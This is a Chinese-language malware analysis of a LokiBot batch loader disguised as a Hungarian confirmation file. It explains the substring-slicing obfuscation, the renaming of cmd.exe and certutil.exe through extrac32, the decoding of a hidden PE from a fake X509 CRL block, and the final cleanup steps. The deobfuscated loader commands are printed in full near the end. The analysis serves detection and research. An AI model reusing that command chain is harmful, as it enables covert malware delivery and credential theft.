# [sample] LokiBot 匈牙利语确认单伪装批处理样本（megerosites.cmd · 滚动下标切片重构与伪 X509 CRL 藏载 PE · 6a3e2eec）

* **攻击类型**：其他用户行为诱骗（Windows 批处理多变量滚动下标切片混淆 + LOLBin 拷贝伪装与伪造 X.509 CRL 证书块藏载执行 / Batch Substring Crypter） · 以“匈牙利语确认单”文件名诱导双击，脚本头部植入 `COMCOM` 与 UTF-16 BOM 字节干扰解析，通过 456 行动态重洗牌映射表 `%变量:~i,1%` 在运行期逐字符拼装出所有指令，再滥用 `extrac32.exe` 复制并重命名 `cmd.exe` 与 `certutil.exe`，将尾部 2.82 MB 伪造 X.509 CRL 块双阶段解码还原为 `1.02 MB` Win32 Delphi 可执行载荷
* **活跃时间与地区**：2024-07-25 首次捕获（MalwareBazaar 归档） · 面向 Windows 桌面端用户（原档案记录原始文件名 `megerosites.cmd` 对应匈牙利语 *megerősítés*“确认/回执”）；具体实际感染量与涉案金额未在公开样本档案中披露
* **涉事软件与样本**：
  * **诱饵载体文件名**：`megerosites.cmd`（原档案记录交付文件名；本地解包体积 `3,220,162` 字节，由 `398,474` 字节混淆批处理区与 `2,821,664` 字节伪 `X509 CRL` Base64 数据区构成）
  * **恶意家族与归属标签**：`LokiBot` / `Loki` / `LokiBot-SubstringCrypter-CMD`（原档案与 MalwareBazaar 情报归属标签：`Loki`）
  * **本地落地过渡与执行文件**：`C:\Users\Public\alpha.exe`（由 `extrac32` 复制自 `cmd.exe`）、`C:\Users\Public\kn.exe`（由 `extrac32` 复制自 `certutil.exe`）、`C:\Users\Public\CLEAN.GIF`（2,052,098 字节中间 ASCII 十六进制文件）、`C:\Users\Public\Libraries\CLEAN.COM`（最终释放执行的 `1,026,048` 字节 Win32 Delphi PE 文件，SHA-256：`1da560c9b053a8caf0b89f42196427c7075138b619879a8508736fd8451ecab8`）
  * **SHA-256**：`6a3e2eecb7f7f464c57a7159570d2d55c6893839be852af898089550265f5dfc`
  * **本地样本总库**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/LokiBot-SubstringCrypter-CMD_6a3e2eecb7f7_6a3e2eecb7f7f464c57a7159570d2d55c6893839be852af898089550265f5dfc.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/LokiBot-SubstringCrypter-CMD_6a3e2eecb7f7f464.cmd`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：以匈牙利语确认单命名投递并使用多轮变量切片消除明文关键字

* **行为序列与强迫交互**：
  1. 依据原档案记录，攻击者将批处理加载器命名为 `megerosites.cmd`（匈牙利语 *megerősítés* 意为“确认/回执”），在办公或业务确认邮件场景下诱导用户双击打开。
  2. 脚本第 0 行在首部写入非标准魔数 `COMCOM` 与 UTF-16LE BOM（`0xFF 0xFE`）以干扰文本解析器和静态签名的编码识别，随后定义初始 64 字符映射表 `set "_ÄÅÇÉ=SNXfle@awg2GkFdHAunU63OB51t8IzTbYhZcsprQ9jmDRK7iqP4JVyvCWx 0LMoE"`。
  3. 第 1 至第 455 行利用扩展字节变量名（`_ÄÅÇÉ`、`_ÄÅÇ`、`_ÄÅ`）并穿插未定义空变量（`%ÇÉÑÖÜáà%`），在每行使用 `%变量:~索引,1%` 从上一行映射表提取字符重新生成下一张乱序 64 字符表，从而在静态全文中彻底抹除 `cmd`、`certutil`、`extrac32` 与路径字符串。
* **真实诱骗原话 / 界面文案**：原文未披露投递邮件正文具体话术（仅原档案记载诱饵文件名为匈牙利语确认单主题 `megerosites.cmd`，脚本内部无 UI 对话框或密码输入框）。

#### 阶段 2：滥用 `extrac32.exe` 拷贝重命名系统工具规避命令行审计

* **行为序列与强迫交互**：
  1. 用户双击运行后，`cmd.exe` 逐步展开前 455 行环境变量并还原出第 456 至第 465 行的真实批处理命令；脚本首先执行 `@echo off` 隐藏后续命令输出窗口内容。
  2. 为回避终端检测规则对 `certutil.exe -decodehex` 的常规进程行为监控，脚本先调用 Windows 自带 CAB 提取工具 `C:\Windows\System32\extrac32 /C /Y` 将 `cmd.exe` 复制到公共目录并重命名为 `C:\Users\Public\alpha.exe`。
  3. 紧接着以改名后的 `alpha.exe /c` 驱动 `extrac32` 将 `C:\Windows\System32\certutil.exe` 复制并重命名为 `C:\Users\Public\kn.exe`，将敏感的系统工具调用全部转移至公共目录下的自定义文件名进程中执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：双阶段 `certutil -decodehex` 从伪造 `X509 CRL` 证书块提取内嵌载荷

* **行为序列与强迫交互**：
  1. 批处理文件第 466 行（偏移 `398,474` 起至文件末尾，总计 `2,821,664` 字节）嵌入了伪装为证书吊销列表（`-----BEGIN X509 CRL----- ... -----END X509 CRL-----`）的超大 Base64 数据块，占整份样本体积的 87.6%。
  2. 伪装进程 `alpha.exe` 调用 `C:\Users\Public\kn -decodehex -F "%~f0" "C:\Users\Public\CLEAN.GIF" 9`，利用模式参数 `9`（`CRYPT_STRING_BASE64X509CRLHEADER`）自动剥离 CRL 标记并从批处理自身解码出 `2,052,098` 字节的 ASCII 十六进制文本 `CLEAN.GIF`（伪装为图片后缀）。
  3. 随后再次执行 `C:\Users\Public\kn -decodehex -F "C:\Users\Public\CLEAN.GIF" "C:\Users\Public\Libraries\CLEAN.COM" 12`（模式参数 `12` 即 `CRYPT_STRING_HEXRAW`），将十六进制文本还原为完整的 `1,026,048` 字节 Win32 PE 可执行文件 `CLEAN.COM`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：拉起 `CLEAN.COM`、抹除中间痕迹并开展凭据窃密

* **行为序列与强迫交互**：
  1. 解码完成后，脚本判断 `C:\Users\Public\Libraries\CLEAN.COM` 存在即执行 `start C:\Users\Public\Libraries\CLEAN.COM` 拉起恶意二进制进程。
  2. 紧接着通过 `alpha.exe` 连续删除 `kn.exe`、`CLEAN.GIF` 与 `alpha.exe` 自身后调用 `exit` 退出。
  3. 依据原档案与 MalwareBazaar 家族情报，该 `1,026,048` 字节可执行体（静态提取可见 `MZP` 头部、Borland Delphi `TObject`/`OleVariant` 结构及 `WinInet`/`ShellAPI`/`advapi32.dll` 依赖，文件尾附加 76 字节 `PADDINGXXPADDING` 填充）对应经典凭据窃密木马 `LokiBot`，用于窃取浏览器、邮件客户端及 FTP/SSH 存储凭据（注：内嵌 PE 的 C2 地址位于内部逻辑中，未在静态未脱壳状态下直接明文暴露）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **文件分区与双层编码结构（实样 `6a3e2eec...cmd`，3,220,162 字节）**：
  * **头部分区（0x00–0x08）**：硬编码魔数 `434f4d434f4dfffe`（`COMCOM` + UTF-16LE BOM）。
  * **脚本混淆区（0–398,473 字节）**：456 行动态更新的 64 字符映射表，使用多字节环境变量名（`\xc4\xc5\xc7\xc9` 等）与 `%<var>:~<idx>,1%` 子串下标切片拼出第 456–465 行指令。
  * **伪证书载荷区（398,474–3,220,162 字节）**：`-----BEGIN X509 CRL-----` 至 `-----END X509 CRL-----`，Base64 解码为 `4d5a5000...`（ASCII 十六进制形式 `MZP` 头，总长 `2,052,098` 字节，结尾带十六进制编码 `PADDINGXXPADDING`），再经十六进制解码得到 `1,026,048` 字节 Win32 Delphi PE（SHA-256：`1da560c9b053a8caf0b89f42196427c7075138b619879a8508736fd8451ecab8`）。
* **静态模拟展开后的真实批处理核心指令（还原自本地 `.cmd` 第 456–465 行）**：

```bat
@echo off
C:\Windows\System32\extrac32 /C /Y C:\Windows\System32\cmd.exe "C:\Users\Public\alpha.exe" > nul &
C:\Users\Public\alpha /c extrac32 /C /Y C:\Windows\System32\certutil.exe C:\Users\Public\kn.exe > nul &
C:\Users\Public\alpha /c C:\Users\Public\kn -decodehex -F "%~f0" "C:\Users\Public\CLEAN.GIF" 9 > nul &
C:\Users\Public\alpha /c C:\Users\Public\kn -decodehex -F "C:\Users\Public\CLEAN.GIF" "C:\Users\Public\Libraries\CLEAN.COM" 12 > nul &
if exist C:\Users\Public\Libraries\CLEAN.COM start C:\Users\Public\Libraries\CLEAN.COM > nul &
C:\Users\Public\alpha /c del /q "C:\Users\Public\kn.exe" / A / F / Q / S > nul &
C:\Users\Public\alpha /c del /q "C:\Users\Public\CLEAN.GIF" / A / F / Q / S > nul &
del "C:\Users\Public\alpha.exe" / A / F / Q / S > nul &
exit
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原有样本档案及本地实样 `LokiBot-SubstringCrypter-CMD_6a3e2eecb7f7f464.cmd` 静态完整解码整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/6a3e2eecb7f7f464c57a7159570d2d55c6893839be852af898089550265f5dfc/](https://bazaar.abuse.ch/sample/6a3e2eecb7f7f464c57a7159570d2d55c6893839be852af898089550265f5dfc/)（来源池：`live_malwarebazaar`；原档案记录原始文件名 `megerosites.cmd`）
  * **SHA-256**：`6a3e2eecb7f7f464c57a7159570d2d55c6893839be852af898089550265f5dfc`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/LokiBot-SubstringCrypter-CMD_6a3e2eecb7f7_6a3e2eecb7f7f464c57a7159570d2d55c6893839be852af898089550265f5dfc.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/LokiBot-SubstringCrypter-CMD_6a3e2eecb7f7f464.cmd`
  * **关联本地历史归档路径**：[6a3e2eecb7f7f464c57a7159570d2d55c6893839be852af898089550265f5dfc.cmd](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/6a3e2eecb7f7f464/6a3e2eecb7f7f464c57a7159570d2d55c6893839be852af898089550265f5dfc.cmd)；[6a3e2eecb7f7f464c57a7159570d2d55c6893839be852af898089550265f5dfc.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/6a3e2eecb7f7f464/6a3e2eecb7f7f464c57a7159570d2d55c6893839be852af898089550265f5dfc.zip)
